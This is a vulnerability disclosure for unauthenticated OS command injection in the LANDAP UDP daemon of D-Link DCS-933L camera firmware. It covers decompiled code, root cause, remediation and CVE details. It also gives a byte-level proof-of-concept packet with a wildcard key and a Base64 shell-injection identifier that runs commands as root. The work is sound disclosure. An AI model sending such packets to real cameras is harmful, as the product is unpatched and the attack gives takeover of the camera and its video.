# [CVE-2026-156354] D-Link DCS-933L v1.14.11 OS Command Injection in the LANDAP discovery daemon `lanconfig`

## VulDB Submission Fields

- Vendor: D-Link
- Product: DCS-933L
- Version or Commit: v1.14.11
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/d-link-dcs-933l/01-landap-change-idpassword-command-injection
- Description:

```
An OS command injection vulnerability was discovered in D-Link DCS-933L firmware v1.14.11 (final firmware, hardware revision A). The camera ships /bin/lanconfig, the LANDAP UDP discovery/configuration daemon used by D-Link setup tools, listening on UDP port 62976. The LANDAP_CHANGE_IDPASSWORD command (opcode 0x00A4) is handled by landap_change_idpassword(), which Base64-decodes the new administrator identifier from offset 0x96 of the UDP payload and validates it with check_id_char(). That validator only rejects bytes below 0x21, the colon character and 0x7f, so shell metacharacters such as ', ;, $, { and } are accepted. The validated identifier is interpolated with sprintf() into the shell command "sed -e 's/^%s:/%s:/' /etc/passwd > /etc/newpw" and the result is passed to system() as root. A packet whose 6-byte key field is FF FF FF FF FF FF matches a second, hardcoded key compiled into the binary and passes the protocol key gate. Protocol authentication in landap_authentication() compares the Base64-decoded value at offset 0x16 with the stored administrator password, but succeeds unconditionally while the camera still runs with the factory-default empty administrator password. An attacker on the local network can therefore execute arbitrary operating-system commands on a factory-default camera without any credentials by sending one UDP packet; when a password has been set, the same packet with the Base64-encoded password gives authenticated command execution. Reproduction: a 288-byte UDP packet to port 62976 with key FF*6 and the newid field Base64("x';ls>/pp;'") causes /bin/sh -c to run "sed -e 's/^admin:/x';ls>/pp;'"'':/' /etc/passwd > /etc/newpw" and the ls output appears in /pp on the camera. v1.14.11 is the last published DCS-933L firmware (EOL, no fix available). Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H (8.8) for factory-default devices.
```

---

## Technical Disclosure

### Summary

`/bin/lanconfig` implements the LANDAP protocol, a UDP-based discovery and configuration
service that D-Link's Windows setup tools use to find and provision cameras on the local
network. The daemon binds UDP port 62976 and processes 19 packet opcodes. The
password-change opcode (0x00A4) builds a `sed` command from packet-controlled strings and
executes it with `system()` as root. The input validator for the new administrator
identifier is a blacklist that rejects only control characters, space, `:` and `0x7f`,
leaving every shell quoting and chaining metacharacter available. The protocol-level
authentication that should protect this opcode is satisfied automatically while the camera
is in its factory-default state (empty administrator password), and the protocol key check
accepts a hardcoded wildcard key, so on an unconfigured camera the command executes with no
credentials at all.

### Affected Product and Firmware

| Field | Value |
| --- | --- |
| Vendor | D-Link |
| Product | DCS-933L (Day/Night Cloud Camera 1150, hardware revision A1) |
| Tested firmware | v1.14.11 (build date 2016-12-14, released Feb 2017; final EOL firmware) |
| Image file | `dcs933l_v1.14.11.bin`, 8,388,608 bytes |
| SHA-256 | `fd70e272003f099ee62f8053e88487f7cf29fa86cc5ea1ba2271561d07a891f3` |
| CPU / ABI | Ralink RT3352, MIPS32 little-endian, MIPS-II, uClibc 0.9.28 |
| Vulnerable binary | `/bin/lanconfig`, 119,996 bytes, MD5 `851413789c91a401e406bb3f03315eba` |
| Entry point surface | UDP port 62976 (LANDAP), started by `/sbin/lan.sh` at every boot |

The image contains a U-Boot bootloader, an LZMA uImage kernel (Linux 2.6.21) and an
LZMA-compressed cpio root filesystem. `/bin/lanconfig` is started by `/sbin/lan.sh` with no
arguments and keeps running for the lifetime of the device.

### Vulnerability Details and Root Cause

Packet reception and dispatch happen in `ipd_rcv()` (`0x004092d8`). After the magic and key
checks the function dispatches opcodes `0x00A1`-`0x00DF` through a jump table after calling
`landap_authentication()`, and opcodes below `0x00A1` through a second jump table without
further checks:

```c
int ipd_rcv(int sock)
{
    int n = recvfrom(sock, buf, 0x1770, 0, &from, &flen);
    if (n <= 0)            return -1;
    if ((b[0] << 8 | b[1]) != 0xFDFD) return -1;        /* magic */
    if (memcmp(buf+6, session_key, 6) != 0 &&           /* negotiated key  */
        memcmp(buf+6, "\xff\xff\xff\xff\xff\xff", 6) != 0)  /* static key @0x459464 */
        return -1;
    ...
    if (opcode < 0xA1) { dispatch_table_low[opcode](...); return; }
    if (landap_authentication(buf) != 0) { send_error(2); return; }
    ...
    dispatch_table_high[opcode - 0xA1](...);
}
```

`landap_authentication()` (`0x00410bbc`) loads the stored administrator password with
`reload_syspassword()`, Base64-decodes the string at packet offset `0x16` and compares it
with the stored password. When the stored password is empty - the factory-default state -
the comparison is skipped and authentication succeeds for any packet:

```c
pw_len = min(strlen(sys_password), 12);
got_len = Base64_Decode(buf + 0x16, strlen(buf + 0x16), decoded);
if (got_len == pw_len && memcmp(decoded, sys_password, pw_len) == 0) goto ok;
if (pw_len == 0) goto ok;                 /* factory default: accept anything */
return -1;
ok: /* session key is then read from offset 0x56 */
```

Opcode `0x00A4` reaches `landap_change_idpassword()` (`0x00410ed4`):

```c
/* packet offset 0x96: length-prefixed-by-NUL Base64 string */
id_len = Base64_Decode(buf + 0x96, strlen(buf + 0x96), new_id);   /* stack buf  */
if (id_len >= 13) { error(1); }                     /* at most 12 bytes       */
...
if (check_id_char(new_id) != 0)      { error(3); }  /* weak blacklist         */
if (check_password_char(new_pw) != 0) { error(4); }  /* strict whitelist       */
nvram_bufset(0, "AdminID",       new_id);
nvram_bufset(0, "AdminPassword", new_pw);

strncpy(stack_0xa0, sys_adminid_or_password, 0x40);     /* current value  */
sprintf(stack_0x130, "sed -e 's/^%s:/%s:/' /etc/passwd > /etc/newpw",
        stack_0x128, stack_0xa0);                       /* new_id embedded */
system(stack_0x130);                                    /* <-- root shell  */
system("cp /etc/newpw /etc/passwd");
system("rm -f /etc/newpw");
...
sprintf(cmd, "chpasswd.sh %s %s", ...);
system(cmd);
```

`check_id_char()` (`0x00414760`) is a character blacklist:

```c
for (i = 0; i < strlen(id); i++) {
    unsigned char c = id[i];
    if (c < 0x21 || c == ':' || c == 0x7f) return 1;   /* reject */
}
return 0;                                              /* everything else accepted */
```

Single quote `'` (0x27), semicolon `;` (0x3b), dollar `$` (0x24), braces `{}` (0x7b/0x7d)
and redirection `>` (0x3e) are all accepted. Breaking out of the single-quoted `sed`
argument therefore requires no unusual characters, and `${IFS}` substitutes for the
rejected space when a space is needed.

### Vulnerable Component / Function / Call Chain

```
lanconfig (UDP 62976)
 └─ ipd_rcv                       0x004092d8
     ├─ recvfrom                  PLT
     ├─ memcmp (key gate)         PLT     vs session key 0x0045c2c8 / static FF*6 0x00459464
     ├─ landap_authentication     0x00410bbc
     │   ├─ reload_syspassword    0x00410af0   (nvram AdminPassword; empty = accept)
     │   └─ Base64_Decode         0x00410798
     └─ opcode 0x00A4 -> landap_change_idpassword  0x00410ed4
         ├─ Base64_Decode         0x00410798   (new id  @0x96, new password @0xd6)
         ├─ check_id_char         0x00414760   (blacklist: <0x21, ':', 0x7f only)
         ├─ check_password_char   0x00414860   (whitelist [0-9A-Za-z])
         ├─ sprintf               PLT  "sed -e 's/^%s:/%s:/' /etc/passwd > /etc/newpw"
         ├─ system                PLT          <-- command injection
         ├─ system                PLT  "cp /etc/newpw /etc/passwd"
         ├─ system                PLT  "rm -f /etc/newpw"
         └─ system                PLT  "chpasswd.sh %s %s"
```

### Authentication Requirements and Attack Conditions

- **Protocol key gate:** satisfied with the static wildcard key `FF FF FF FF FF FF`
  (`.data` at `0x00459464`); no negotiation required.
- **Password authentication (opcode >= 0xA1):** on a factory-default camera the stored
  administrator password is empty and `landap_authentication()` accepts any packet. After a
  password has been configured the packet must carry `base64(password)` at offset `0x16`.
- **Device state:** none. The daemon runs from first boot; the injection does not depend on
  clock state or hardware.
- **Network position:** the same layer-2/layer-3 network as the camera. The LANDAP port is
  not exposed through the mydlink cloud relay, so this is a LAN attack surface (AV:A/AV:L).
- **Payload constraint:** the new identifier must be at most 12 bytes after Base64 decoding
  and must avoid space and `:`; both are easily worked around with `;` chaining and
  `${IFS}`.

### Proof of Concept and Reproduction

The PoC is a single UDP packet (see `poc.py`):

```
fd fd          magic
01 00          version
a4 00          opcode 0x00A4 (wire is little-endian)
ff ff ff ff ff ff   wildcard key
00 ...         pad to offset 0x16
"Y29kZWMx" 00  Base64(admin password)      -- omitted entirely for a factory-default camera
00 ...         pad to offset 0x96
"eCc7bHM+L3BwOyc=" 00   Base64("x';ls>/pp;'")   -- injected identifier
00 ...         pad to offset 0xd6
"bmV3cGFzczEyMw==" 00  Base64("newpass123")     -- new password (must be [0-9A-Za-z])
```

The daemon executes, as root:

```
/bin/sh -c sed -e 's/^admin:/x';ls>/pp;'':/' /etc/passwd > /etc/newpw
```

which runs `ls>/pp` between the two quoted fragments, then `cp /etc/newpw /etc/passwd` and
`rm -f /etc/newpw`. The directory listing of `/` appears in `/pp` on the camera.

Observed output of `/pp` (re-hosted firmware):

```
media
lib
dev
etc_ro
alphapd.log
pp
tmp
etc
x
home
```

### Observed Results and Evidence

The firmware was re-hosted with `qemu-mipsel-static` (user mode) over the extracted cpio
root filesystem, with a file-backed replacement for `libnvram`; **no `lanconfig` code was
modified**. The daemon bound UDP 62976 exactly as on the device.

1. Packet with opcode `0x00A4`, wildcard key and `base64("codec1")` (a configured
   administrator password) and newid `base64("x';id>/p;'")`: the file `/p` is created by the
   shell (size 0 - the emulation root lacks an `id` binary), proving that `/bin/sh` ran the
   injected fragment.
2. Same packet with newid `base64("x';ls>/pp;'")`: `/pp` is created containing the 110-byte
   `ls` listing shown above - full command execution with output capture.
3. With the stored password emptied (factory-default state) and the offset-`0x16` field
   removed from the packet, the same injection still executes: unauthenticated command
   execution on a factory-default camera.
4. Packets whose key field is neither the session key nor `FF*6` are silently dropped
   before authentication, confirming the key gate's behaviour.

### Security Impact

`lanconfig` runs as root. On a factory-default camera (the state in which every camera
ships and in which it is discovered on the customer LAN by the setup tool) an attacker on
the same network executes arbitrary commands with no credentials. The command runs as part
of the password-change flow, so the attacker can additionally set an arbitrary
administrator password and identifier (`chpasswd.sh %s %s`), harvesting full administrative
control of the camera, its video stream and any stored credentials, and using the camera as
a network pivot. After configuration, an attacker who knows or recovers the administrator
password retains the same capability.

### CWE and CVSS

- Primary weakness: `CWE-78` - Improper Neutralization of Special Elements used in an OS
  Command ('OS Command Injection')
- Proposed CVSS v3.1 (factory default, no credentials): `AV:A/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H` (8.8)
- With a configured password: `AV:A/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H` (8.0)

`AV:A` reflects the LAN-bound UDP discovery service (adjacent network). Scope is changed
(`S:C`) because the injected command escapes the LANDAP service context to the operating
system.

### Related CVEs / Novelty Analysis

- The 2016 SEARCH-LAB "LANDAP stack overflow" (fixed in DCS-930L v2.14.04, DCS-932L
  v1.14.04, referenced in D-Link SAP10062) is a memory-corruption bug in LANDAP packet
  parsing; it was fixed before this firmware and is a different root cause from the
  `system()` injection documented here.
- `CVE-2016-11021` (KEV) is an authenticated command injection in the `alphapd` HTTP
  handler `setSystemCommand` - a different binary, protocol and sink.
- `CVE-2019-10999` (`WEPEncryption` stack overflow in `alphapd`) and the 2024-2026 DCS-932L
  2.18.x CVEs (`gpio`, `ucp`, `udev`, `setSystemAdmin`, ...) concern other binaries and
  functions.
- No public CVE, advisory or exploit covers `lanconfig` command injection, the LANDAP
  password-change opcode, or UDP port 62976 on any D-Link product. v1.14.11 fixed the
  LANDAP *stack overflow* and removed the *arbitrary file upload interface*, but the
  command injection in `landap_change_idpassword()` is present in this final firmware,
  which is EOL without a fix.

### Suggested Remediation

- Do not invoke `system()`/`sed` to modify `/etc/passwd`; use `fopen`/`fputs` on a private
  file, or the `chpasswd.sh` script with strictly validated arguments.
- Replace `check_id_char()`'s blacklist with a whitelist (`[0-9A-Za-z_.-]`).
- Require `landap_authentication()` to succeed against a non-empty password, and reject the
  static `FF*6` key; negotiate a random session key on verification.
- Bind the LANDAP service to the setup phase only (until first-time configuration
  completes) or require operator action before accepting configuration packets.

### Disclosure Status

- Discovered and verified: 2026-11 (re-hosted firmware, dynamic PoC).
- Reported to the vendor through the coordinated disclosure process; product is EOL (no vendor patch expected).
- CVE-2026-156354 assigned (VDB-462212).
